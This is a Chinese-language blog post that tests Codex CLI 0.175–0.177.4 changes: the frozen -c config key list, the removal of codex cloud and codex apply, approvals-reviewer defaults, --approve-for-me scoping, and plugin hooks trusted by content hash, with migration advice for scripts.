---
title: "Codex CLI 0.177 实测：-c 只认旧配置键，codex cloud 和 apply 已删除，插件 hook 按内容哈希信任"
description: "OpenAI Codex CLI 0.175.0 到 0.177.4（2026-12-09 至 12-13）有几处会直接打断脚本和自动化的改动：-c / --config 只接受一张冻结的旧键表，新键和拼错的键直接报错退出；codex cloud、codex apply 被删除，改用 codex exec --cloud；插件可以在 plugin.json 里声明 hook，信任绑定在声明和整个插件包的哈希上。本文在 0.174.0、0.175.0、0.176.0-alpha.22 和 0.177.4 上实测了 -c 键检查、云端命令删除后的报错、默认审批人、resume 保存的 reviewer、--approve-for-me 跨 /new、插件 hook 的审核和失效，以及 hook 拦截命令时回给模型的内容，并对照 Claude Code、OpenCode、Hermes 的做法。"
author: Remy
pubDate: 2026-12-13T09:30:00+08:00
lang: zh
tags:
  - ai-agents
  - agent-harness
  - ai-coding
  - security
  - developer-tools
series: agent-harness
---

**结论先说：** Codex CLI 从 0.174.0 升到 0.177.4（最新正式版，北京时间 2026-12-13 发布），脚本最容易出事的是两处。[1][2][3] 第一，`-c` / `--config` 只认一张冻结的旧配置键表，表外的键（包括 0.175 新加的 `tui.max_conversation_width`、0.174 帮助里自己举例的 `sandbox_permissions`、以及任何拼错的键）直接报 `unknown configuration field`，退出码 1；0.174 对这些键一律静默收下。第二，`codex cloud` 和 `codex apply` 被删除，旧命令报 `unrecognized subcommand`，退出码从 1 变成 2，提交云端任务改用 `codex exec --cloud --env <ID>`。另外插件现在可以在 `plugin.json` 里声明 hook，信任绑在声明和整个插件包的哈希上，插件一更新 hook 就停跑，但工具调用照样执行。release notes 里「审批请求默认交给你」这一条，正式版用户其实没碰到变化，只有 12 月上旬用过 alpha 的人要回头检查旧会话。

| 你现在的情况 | 该做什么 |
| --- | --- |
| 想升级 | `npm i -g @openai/codex@0.177.4`，`codex --version` 应显示 `codex-cli 0.177.4` |
| 脚本里有 `-c model=…`、`-c approval_policy=…`、`-c sandbox_mode=…` | 照常能用，这些在旧键表里。能换成专用参数的就换：`-m`、`-s`，TUI 用 `-a` |
| 脚本里 `-c` 了表外的键 | 升级后整条命令失败。把它写进 `config.toml` 或 `[profiles.<名字>]`，命令行用 `-p <名字>` 选；开关功能用 `--enable` / `--disable` |
| 先确认哪些 `-c` 会挂 | 在 0.177.4 上把脚本里的命令原样跑一遍，失败的那条会打印出具体键名，模型请求一次都不发 |
| CI 里调 `codex cloud exec --env X "…"` | 改成 `codex exec --cloud --env X "…"`，要机器可读就加 `--json`。`--attempts`、`--branch` 没有对应参数 |
| 用 `codex apply` / `codex a` 把云端 diff 拉到本地 | CLI 里没有替代命令了，检查脚本是否靠退出码 1 判断「未登录」：现在是 2 |
| 12 月 2 日到 8 日之间用过 0.175 / 0.176 的 alpha | 那段时间建的会话存着 `auto_review`，0.177.4 resume 时还会走自动审查。resume 时加 `-c 'approvals_reviewer="user"'` 改回 |
| 依赖 `--approve-for-me` | 0.175 起只对启动时那个会话生效，`/new` 出来的新会话回到 Ask for approval |
| 装了带 hook 的插件 | 启动时在「Hooks need review」里审核，或 `/hooks` 里按 `t` 信任。插件更新后要重新信任，否则 hook 不跑 |

<figure class="not-prose my-6"><svg viewBox="0 0 780 273" role="img" aria-label="0.177 怎么处理 -c / --config（0.174 全部放行）" xmlns="http://www.w3.org/2000/svg" style="width:100%;height:auto;max-width:780px;display:block;margin:0 auto;font-family:inherit;color:inherit" fill="currentColor"><text x="10.0" y="24.0" font-size="15" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">0.177 怎么处理 -c / --config（0.174 全部放行）</text><rect x="10.0" y="40.0" width="360.0" height="46.5" rx="5" fill="#3b82f6" fill-opacity="0.12" stroke="#3b82f6" stroke-opacity="0.55"/><text x="18.0" y="58.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">codex [exec] -c key=value</text><text x="18.0" y="76.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">命令行上每个 -c 先单独检查，不管写在子命令前还是后</text><rect x="410.0" y="40.0" width="360.0" height="61.0" rx="5" fill="#8b5cf6" fill-opacity="0.12" stroke="#8b5cf6" stroke-opacity="0.55"/><text x="418.0" y="58.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">冻结键表 legacy_fields</text><text x="418.0" y="76.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">0.175 时的配置键名单，以后加的新键不进表。逐段匹配，map 的</text><text x="418.0" y="90.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">key 用 * 通配。app-server 子命令跳过检查</text><line x1="370.0" y1="63.2" x2="408.0" y2="63.2" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M408.0,63.2 L402.6,65.9 L402.6,60.6 z" fill="currentColor" fill-opacity="0.6"/><line x1="590.0" y1="101.0" x2="200.0" y2="129.0" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M200.0,129.0 L205.2,126.0 L205.6,131.2 z" fill="currentColor" fill-opacity="0.6"/><line x1="590.0" y1="101.0" x2="590.0" y2="129.0" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M590.0,129.0 L587.4,123.6 L592.6,123.6 z" fill="currentColor" fill-opacity="0.6"/><rect x="10.0" y="131.0" width="370.0" height="75.5" rx="5" fill="#10b981" fill-opacity="0.12" stroke="#10b981" stroke-opacity="0.55"/><text x="18.0" y="149.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">在表里</text><text x="18.0" y="167.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">照旧当 TOML 覆盖 config.toml，优先级最高。不打印弃用警告</text><text x="18.0" y="181.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">例：model、approval_policy、approvals_reviewer、sandbox_mode、</text><text x="18.0" y="196.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">shell_environment_policy.inherit、model_providers.&lt;名字&gt;.*</text><rect x="400.0" y="131.0" width="370.0" height="90.0" rx="5" fill="#ef4444" fill-opacity="0.12" stroke="#ef4444" stroke-opacity="0.55"/><text x="408.0" y="149.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">不在表里</text><text x="408.0" y="167.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">Error: unknown configuration field `…` for -c/--config，退出</text><text x="408.0" y="181.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">码 1，模型请求一次都不发</text><text x="408.0" y="196.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">例：tui.max_conversation_width（0.175 新键）、</text><text x="408.0" y="210.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">sandbox_permissions（0.174 帮助里自己举的例子）、拼错的键</text><rect x="10.0" y="237.0" width="760.0" height="26.0" rx="5" fill="#f59e0b" fill-opacity="0.14"/><text x="18.0" y="254.0" font-size="11" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">0.174：任何键都收下，不认识的静默忽略，退出码 0</text></svg></figure>

## 0.175 到 0.177 改了什么

上一期写到 0.174.0。之后的正式版有 0.175.0（北京时间 12-09）、0.176.0（12-11 凌晨）、0.176.1、0.177.0（12-11）、0.177.1、0.177.3（12-12）和 0.177.4（12-13），其中 0.176.1、0.177.1、0.177.4 的 release notes 是空的，0.177.3 只把内置模型目录的默认模型换成 GPT-6.3 Astra。[1][2][3][4] 跟 harness 行为有关的是这些：

- **`-c` 弃用并限定旧键（#65357）。** 帮助里改写成「Deprecated. Override a legacy configuration key」，键名要在一张冻结表里，表外一律拒绝，不需要 `--strict-config`。[5]
- **删除 `codex cloud`、`codex apply`（#65173），加入 `codex exec --cloud`（#65586）。**[6][7]
- **插件声明 hook（#65316）。** Agent Plugin 的 `plugin.json` 可以通过 `extensions.com.openai.hooks` 指向 hook 文件，走现有的 hook 审核流程。[8]
- **`--approve-for-me` 只管第一个会话（#65563）。**[9]
- **审批默认交给你（#66480）。** 写在 0.176.0 的 notes 里，实际上 0.175.0 已经带上了，下面单独讲。[10]
- **0.177.0 的几处修复。** 自动压缩期间发的 steer 会进入压缩后的第一个请求（#66531）；宿主程序可以按模型步骤收窄工具（#66530）；可被 hook 拦截或改写的 shell 和 patch 参数不再写进发给模型的元数据，拦截时也不再回显原命令（#66517）；恢复 worker 时保留对工作区元数据的沙箱保护（#66576）。[3][11]

## -c 现在只认一张冻结的键表

0.174 的 `-c key=value` 是个万能后门：键用点号分层，值按 TOML 解析，解析不了就当字符串，然后叠在 `config.toml` 上面。它的问题在于什么都收。键拼错了、键在这个版本还不存在，CLI 都不吭声，配置就是没生效。0.175 把这个口子收窄了：新增的 `legacy_fields.rs` 是一张手写的冻结表，注释里写着「不要随新配置字段重新生成」，也就是说以后加的配置项永远进不了 `-c`。[5] 检查按路径逐段走，`model_providers.<名字>`、`profiles.<名字>` 这类 map 用 `*` 通配，app-server 子命令跳过检查。`codex exec resume` 前后两边的 `-c` 都会查。

实测用同一份 `config.toml`，对 0.174.0 和 0.177.4 各跑八个 `-c`：

![同样的八个 -c：0.174 全部退出码 0；0.177 对 model_reasoning_effort、approval_policy、shell_environment_policy.inherit、model_providers.mock.request_max_retries 照常执行，对 tui.max_conversation_width、sandbox_permissions、not_a_real_key、features.not_a_real_feature 报 unknown configuration field 并退出 1](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/config-flag-legacy-keys.webp)

有三个细节值得记住。一是 0.177 对表内的键不打印任何弃用警告，"Deprecated" 只出现在 `--help` 里，所以「能跑」不代表以后还能跑。二是 `-c sandbox_permissions=["disk-full-read-access"]` 是 0.174 帮助文本里给的示例，现在它自己就被拒了。三是报错发生在启动阶段，模型端一个请求都没收到，CI 里看到的是一条干净的 `Error:` 加退出码 1，比以前「配置悄悄没生效、任务照跑」好查得多。我倒觉得这是这次最有用的改动：它把一类静默错误变成了显式错误，代价是脚本得改一次。

为什么要收这么紧，PR 本身没有长篇解释，但相邻的两个 PR 给了线索。#65578 在统计 `-c` 用量的同时，专门判断「去掉这些 `-c` 之后，TUI 能不能改用共享的后台服务」；#65563 的说明里也写到，`--approve-for-me` 以前会逼着 Codex 用内嵌的 app server。[12][9] 现在的 TUI 默认连本机常驻的后台服务（`/status` 里那行 Local background server，0.174 已经是这样），多个终端窗口共用一个进程，而带了 `-c` 的启动会被排除在外。我的理解是，任意一条 `-c` 都可能改到只对当前这次启动有意义的东西，后台服务没法替每个窗口各记一份，所以只能退回内嵌服务；把 `-c` 冻结在一张已知的键表上，再把常用的覆盖换成专用参数，后台服务才知道每个参数该怎么处理。这是从 PR 推出来的，不是官方说法，但它能解释为什么新键一律不进表。

另外，#65578 会在每次带 `-c` 启动时上报一次用量，以及每个用到的键名（不含值，动态 key 打码），遵守 analytics 关闭设置。[12] OpenAI 显然想看清楚还有谁在用哪些旧键，再决定什么时候彻底拿掉。

迁移时我会按这个顺序处理：

| 旧写法 | 0.177.4 的表现 | 建议改成 |
| --- | --- | --- |
| `-c model="…"` | 照常 | `-m …` |
| `-c sandbox_mode="…"` | 照常 | `-s …` |
| `-c approval_policy="never"` | 照常（banner 显示 `approval: never`） | TUI 用 `-a never`；`codex exec` 没有 `-a`，继续用 `-c` 或写进 profile |
| `-c approvals_reviewer="…"` | 照常 | 0.177 自己的 WARNING 里也教你这么写，可以留着 |
| `-c features.<名字>=true` | 未知 feature 报错 | `--enable <名字>` / `--disable <名字>` |
| `-c tui.max_conversation_width=100` 等新键 | 报错退出 1 | 写进 `config.toml` |
| 一堆零散的 `-c` | 只要有一个表外键整条失败 | 收进 `[profiles.ci]`，命令行 `-p ci` |

## codex cloud 和 codex apply 没了

`codex cloud` 是一组浏览和提交云端任务的子命令（`exec`、`status`、`list`、`apply`、`diff`），`codex apply`（别名 `a`）把云端任务的 diff 用 `git apply` 打到本地。0.175 把它们连同 cloud-tasks 那几个 crate 整个删了，PR 删掉 9,037 行，只加了 87 行。[6] 为了防止旧命令被当成提示词直接开会话，`cloud`、`cloud-tasks`、`apply`、`a` 被登记成「已退役」的根命令，真想把这些词当提示词，要写成 `codex -- apply`。

![0.174：codex cloud 和 apply 因未登录 ChatGPT 报错，退出码 1，exec 不认识 --cloud（退出码 2）；0.177：cloud、apply、a 都是 unrecognized subcommand，退出码 2，codex exec --cloud 要求先登录 ChatGPT，退出码 1](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/cloud-apply-removed.webp)

退出码的变化是脚本里最容易踩的坑。以前没登录时 `codex cloud …` 返回 1，很多 wrapper 会把 1 当成「需要登录」去提示用户；现在是 clap 的参数错误 2。替代品 `codex exec --cloud` 用保存的 ChatGPT 登录态提交提示词，可以用 `--env` 指定保存的云端环境，不指定就从工作目录的 GitHub origin 推断项目；支持图片附件和 `--json`；`codex exec resume <UUID> --cloud` 能接着跑已有的云端线程。[7] 它和旧命令不是一一对应的：`--attempts`、`--branch` 没有了，`list`、`status`、`diff`、`apply` 在 CLI 里也没有对应命令。云端线程需要审批或用户输入时，`exec --cloud` 直接报错退出，不会挂着等。只配了 API key 时它报「Sign in with ChatGPT and reopen Codex to use Cloud.」，退出码 1。

## 审批默认值：notes 写了，正式版其实没变

0.176.0 的 release notes 第一条是「审批请求默认直接交给你，自动审查改由 `approvals_reviewer` 开启」。[2] 读到这句，很容易以为 0.175 是自动审查、0.176 改回人工。翻 PR 和实测之后，事情是这样的：

- 12 月 2 日 main 合入 #65236：`approvals_reviewer` 没写时，如果用内置 openai provider、`guardian_approval` 打开、实际权限是 workspace-write、审批策略是 `on-request` 或 `granular`，默认 reviewer 就是 `auto_review`。[13]
- 12 月 8 日合入 #66480，把这段默认逻辑整个删掉，没写就是 `user`。[10]
- 两个 PR 都进了 0.175.0 的发布分支，所以没有任何一个正式版带着 `auto_review` 默认值出去过。只有这期间打的 alpha（比如 0.176.0-alpha.22）是自动审查。

<figure class="not-prose my-6"><svg viewBox="0 0 780 274" role="img" aria-label="approvals_reviewer 没写时，谁来批（内置 openai provider + workspace-write + on-request）" xmlns="http://www.w3.org/2000/svg" style="width:100%;height:auto;max-width:780px;display:block;margin:0 auto;font-family:inherit;color:inherit" fill="currentColor"><text x="10.0" y="22.0" font-size="14" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">approvals_reviewer 没写时，谁来批（内置 openai provider + workspace-write + on-request）</text><rect x="10.0" y="46.0" width="760.0" height="24.0" rx="3" fill="#3b82f6" fill-opacity="0.16"/><text x="18.0" y="62.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">版本</text><text x="220.0" y="62.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">默认 reviewer</text><text x="340.0" y="62.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">结果</text><rect x="10.0" y="72.0" width="760.0" height="26.0" rx="2" fill="#64748b" fill-opacity="0.03"/><text x="18.0" y="88.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.95">0.174.0（12-04）</text><rect x="214.0" y="76.0" width="112.0" height="18.0" rx="3" fill="#10b981" fill-opacity="0.22"/><text x="220.0" y="89.0" font-size="10.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">user</text><text x="340.0" y="88.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">提权请求交给你；exec 里打 WARNING 后直接拒</text><rect x="10.0" y="100.0" width="760.0" height="40.0" rx="2" fill="#64748b" fill-opacity="0.06"/><text x="18.0" y="116.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.95">main 12-02 合入 #65236</text><rect x="214.0" y="104.0" width="112.0" height="18.0" rx="3" fill="#f59e0b" fill-opacity="0.22"/><text x="220.0" y="117.0" font-size="10.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">auto_review</text><text x="340.0" y="116.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">alpha 版（如 0.176.0-alpha.22）默认交给审查子 agent，exec 里不再打</text><text x="340.0" y="130.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">WARNING</text><rect x="10.0" y="142.0" width="760.0" height="40.0" rx="2" fill="#64748b" fill-opacity="0.03"/><text x="18.0" y="158.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.95">main 12-08 合入 #66480</text><rect x="214.0" y="146.0" width="112.0" height="18.0" rx="3" fill="#10b981" fill-opacity="0.22"/><text x="220.0" y="159.0" font-size="10.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">user</text><text x="340.0" y="158.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">改回默认交给你。两个 PR 都进了 0.175.0，正式版没有发过 auto_review 默</text><text x="340.0" y="172.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">认</text><rect x="10.0" y="184.0" width="760.0" height="26.0" rx="2" fill="#64748b" fill-opacity="0.06"/><text x="18.0" y="200.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.95">0.175.0 / 0.176.x / 0.177.4</text><rect x="214.0" y="188.0" width="112.0" height="18.0" rx="3" fill="#10b981" fill-opacity="0.22"/><text x="220.0" y="201.0" font-size="10.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">user</text><text x="340.0" y="200.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.9">和 0.174 一样；auto_review 只在显式配置或托管要求时启用</text><rect x="10.0" y="222.0" width="760.0" height="42.0" rx="5" fill="#8b5cf6" fill-opacity="0.1" stroke="#8b5cf6" stroke-opacity="0.55"/><text x="18.0" y="240.0" font-size="10.6" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.92">会话会存下自己的 reviewer：alpha 时期新建的会话，用 0.177.4 resume 仍走 auto_review，</text><text x="18.0" y="255.0" font-size="10.6" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.92">直到 resume 时显式写 -c &#x27;approvals_reviewer=&quot;user&quot;&#x27;，新值会存回会话。</text></svg></figure>

实测用内置 openai provider（指向本机的 Responses 兼容服务），`config.toml` 不写审批相关的键，让模型申请在工作区外建文件：

![0.174.0、0.175.0、0.177.4 都打出「configured to ask a human」WARNING，提权请求以 approval request failed 被拒，模型请求 2 次；0.176.0-alpha.22 不打 WARNING，额外发起 4 次审查请求，以 Automatic approval review failed 拒绝，模型请求 6 次](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/default-reviewer-exec.webp)

请求头里的 `x-codex-turn-metadata` 也对得上：0.174、0.175、0.177 每个请求都是 `auto_review_enabled: false`；alpha 的用户请求是 `true`，中间夹着四个 `thread_source: guardian_review`、只读沙箱的审查请求。审查端回的不是合法 JSON，Codex 的拒绝文案写得很清楚：这是审查失败，不代表操作不安全，不要绕过审批。也就是说自动审查是 fail-closed 的，审查器挂了，操作就不执行。

reviewer 最后落到谁，顺序是这样的：命令行 `-c approvals_reviewer=…` 或 `config.toml` 里显式写的值优先，其次是托管配置的要求（`allowed_approvals_reviewers`），都没有时才轮到默认值。0.175 之后默认值只剩 `user` 一种，不再看 provider 和沙箱。`codex exec` 遇到 reviewer 是 `user`、策略是 `on-request` 时会先打 WARNING，然后把交互审批请求当场拒掉，这一点和 0.174 相同。

真正需要处理的是旧会话。Codex 会把 reviewer 存进会话，resume 时沿用（上期写过，0.174 起 `exec resume` 继承策略和 reviewer）。在 alpha 上建的会话，存下的是 `auto_review`，换成 0.177.4 resume 照样走自动审查：

![alpha 建的会话用 0.177.4 resume，仍然发起 4 次 guardian_review 请求；resume 时加 -c approvals_reviewer="user" 后改为人工审批，下一次不带参数的 resume 也保持 user](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/resume-keeps-reviewer.webp)

修法就是 0.177 那段 WARNING 里写的：resume 时加一次 `-c 'approvals_reviewer="user"'`，新值存回会话，之后不用再带。`approvals_reviewer` 在冻结键表里，这条 `-c` 以后也能用。反过来，想在 CI 里用自动审查，就显式写 `approvals_reviewer = "auto_review"`，别指望默认值。实测 0.177.4 显式打开后，行为和 alpha 的默认完全一致。

## --approve-for-me 只管第一个会话

`--approve-for-me` 的意思是「用 workspace-write 沙箱，审批交给自动审查」。0.174 里它一旦在启动时打开，`/new`、`/resume` 出来的新会话也继承这个预设，而且会逼着 TUI 用内嵌的 app server。0.175 把它限定在启动时的那个会话（新启动、resume、fork 都算），之后 `/new` 和 `/resume` 回到正常的启动设置；`codex agents` 例外，整场会话都生效。[9] 只有它一个权限覆盖时，TUI 也能连本机的后台服务了。

![0.174.0：--approve-for-me 启动后执行 /new，/status 仍显示 Permissions: Workspace (Approve for me)；0.177.4：/new 后显示 Workspace (Ask for approval)，且 Server 一行是 Local background server](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/tui-approve-for-me-new.webp)

我认为这个改法是对的。一个「替我批」的开关，作用范围应该是你按下它时看到的那个任务，而不是这个终端窗口里之后开的所有东西。如果你习惯开一个 TUI 一路 `/new` 干活，升级后第二个会话开始会弹审批，这是预期行为，不是 bug。

## 插件可以带 hook 了，信任绑在内容哈希上

Codex 的 Agent Plugin 用 agent-plugins.org 的 1.0.0 清单格式。0.174 里，即使根目录的 `plugin.json` 声明了 hook，Codex 也会跳过。0.175 起，清单里写 `"extensions": {"com.openai": {"hooks": "./.codex-plugin/hooks.json"}}` 就会被发现；文件必须是包内的普通文件，不跟随软链接；hook 和插件的 stdio MCP 服务共用一个隔离的 `PLUGIN_DATA` 目录。[8]

<figure class="not-prose my-6"><svg viewBox="0 0 780 354" role="img" aria-label="plugin.json 里声明的 hook 怎么被信任、什么时候不跑（0.177.4）" xmlns="http://www.w3.org/2000/svg" style="width:100%;height:auto;max-width:780px;display:block;margin:0 auto;font-family:inherit;color:inherit" fill="currentColor"><text x="10.0" y="24.0" font-size="15" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">plugin.json 里声明的 hook 怎么被信任、什么时候不跑（0.177.4）</text><rect x="10.0" y="40.0" width="240.0" height="61.0" rx="5" fill="#3b82f6" fill-opacity="0.12" stroke="#3b82f6" stroke-opacity="0.55"/><text x="18.0" y="58.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">plugin.json</text><text x="18.0" y="76.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">extensions.com.openai.hooks 指向包内文件</text><text x="18.0" y="90.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">（不许跟软链接出包）</text><rect x="270.0" y="40.0" width="240.0" height="61.0" rx="5" fill="#3b82f6" fill-opacity="0.12" stroke="#3b82f6" stroke-opacity="0.55"/><text x="278.0" y="58.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">hooks.json</text><text x="278.0" y="76.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">事件 + matcher + 命令，例如 PreToolUse</text><text x="278.0" y="90.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">^Bash$</text><rect x="530.0" y="40.0" width="240.0" height="61.0" rx="5" fill="#8b5cf6" fill-opacity="0.12" stroke="#8b5cf6" stroke-opacity="0.55"/><text x="538.0" y="58.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">/hooks 里审核</text><text x="538.0" y="76.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">新的或改过的 hook 先列为 review，不跑。</text><text x="538.0" y="90.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">按 t 信任后写入 config.toml</text><line x1="250.0" y1="70.5" x2="268.0" y2="70.5" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M268.0,70.5 L262.6,73.1 L262.6,67.9 z" fill="currentColor" fill-opacity="0.6"/><line x1="510.0" y1="70.5" x2="528.0" y2="70.5" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M528.0,70.5 L522.6,73.1 L522.6,67.9 z" fill="currentColor" fill-opacity="0.6"/><line x1="650.0" y1="101.0" x2="650.0" y2="125.0" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M650.0,125.0 L647.4,119.6 L652.6,119.6 z" fill="currentColor" fill-opacity="0.6"/><rect x="290.0" y="127.0" width="480.0" height="61.0" rx="5" fill="#64748b" fill-opacity="0.12" stroke="#64748b" stroke-opacity="0.55"/><text x="298.0" y="145.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1" font-family="ui-monospace,SFMono-Regular,Menlo,monospace">[hooks.state.&quot;sample@test:…:pre_tool_use:0:0&quot;]</text><text x="298.0" y="163.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">trusted_hash = 声明的哈希</text><text x="298.0" y="177.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">trusted_content_hash = 整个插件包内容的哈希</text><line x1="530.0" y1="188.0" x2="530.0" y2="210.0" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M530.0,210.0 L527.4,204.6 L532.6,204.6 z" fill="currentColor" fill-opacity="0.6"/><rect x="10.0" y="212.0" width="760.0" height="26.0" rx="3" fill="#f59e0b" fill-opacity="0.16"/><text x="18.0" y="229.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">每次要跑时：两个哈希都对得上？</text><line x1="200.0" y1="238.0" x2="200.0" y2="250.0" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M200.0,250.0 L197.4,244.6 L202.6,244.6 z" fill="currentColor" fill-opacity="0.6"/><line x1="580.0" y1="238.0" x2="580.0" y2="250.0" stroke="currentColor" stroke-opacity="0.6" stroke-width="1.5"/><path d="M580.0,250.0 L577.4,244.6 L582.6,244.6 z" fill="currentColor" fill-opacity="0.6"/><rect x="10.0" y="252.0" width="370.0" height="46.5" rx="5" fill="#10b981" fill-opacity="0.12" stroke="#10b981" stroke-opacity="0.55"/><text x="18.0" y="270.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">对得上</text><text x="18.0" y="288.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">运行 hook，环境变量 PLUGIN_DATA 指向插件独立的数据目录</text><rect x="400.0" y="252.0" width="370.0" height="61.0" rx="5" fill="#ef4444" fill-opacity="0.12" stroke="#ef4444" stroke-opacity="0.55"/><text x="408.0" y="270.0" font-size="11.5" text-anchor="start" font-weight="bold" fill="currentColor" fill-opacity="1">对不上（比如插件更新改了 record.py）</text><text x="408.0" y="288.0" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">hook 不运行，exec 里显示 PreToolUse Failed；工具调用照常执行，</text><text x="408.0" y="302.5" font-size="10.5" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.88">不会因此被拦</text><text x="10.0" y="339.0" font-size="10.4" text-anchor="start" font-weight="normal" fill="currentColor" fill-opacity="0.72">0.174 不读 plugin.json 里的 hooks：同一个插件、加 --dangerously-bypass-hook-trust 也不会触发</text></svg></figure>

我做了一个只含 hook 的插件：`PreToolUse` 匹配 `^Bash$`，脚本把调用记到 `$PLUGIN_DATA/calls`。0.174 无论加不加 `--dangerously-bypass-hook-trust` 都不触发，连数据目录都不建；0.177.4 不加时 hook 不跑，加了就跑。TUI 启动时会先拦一道：

![0.177.4 启动时的提示：Hooks need review，1 hook is new or changed，可选 Review hooks、Trust all and continue、Continue without trusting](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/tui-hooks-prompt.webp)

进 `/hooks` 能看到这条 hook 的来源、matcher 和完整命令，按 `t` 信任：

![/hooks 里 PreToolUse 的详情：Source 为 Plugin - sample@test，Matcher ^Bash\$，Command 指向插件目录里的 record.py，Trust 为 New hook - review required](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/tui-hooks-review.webp)

信任写进 `config.toml` 的 `[hooks.state."sample@test:.codex-plugin/hooks.json:pre_tool_use:0:0"]`，里面有两个值：`trusted_hash` 是声明的哈希，`trusted_content_hash` 是整个插件包内容的哈希。后一个是关键。我在 `record.py` 末尾加一行注释，`hooks.json` 一字未动，再跑：

![0.174 加不加 bypass 都不触发插件 hook；0.177 不加 bypass 不触发，加了 Completed；在 /hooks 信任后 exec 正常 Completed，给 record.py 追加一行注释后变成 PreToolUse Failed 且没有记录，删掉这行后恢复 Completed](/assets/codex-cli-0-177-config-flag-cloud-removal-plugin-hooks/plugin-hooks-trust.webp)

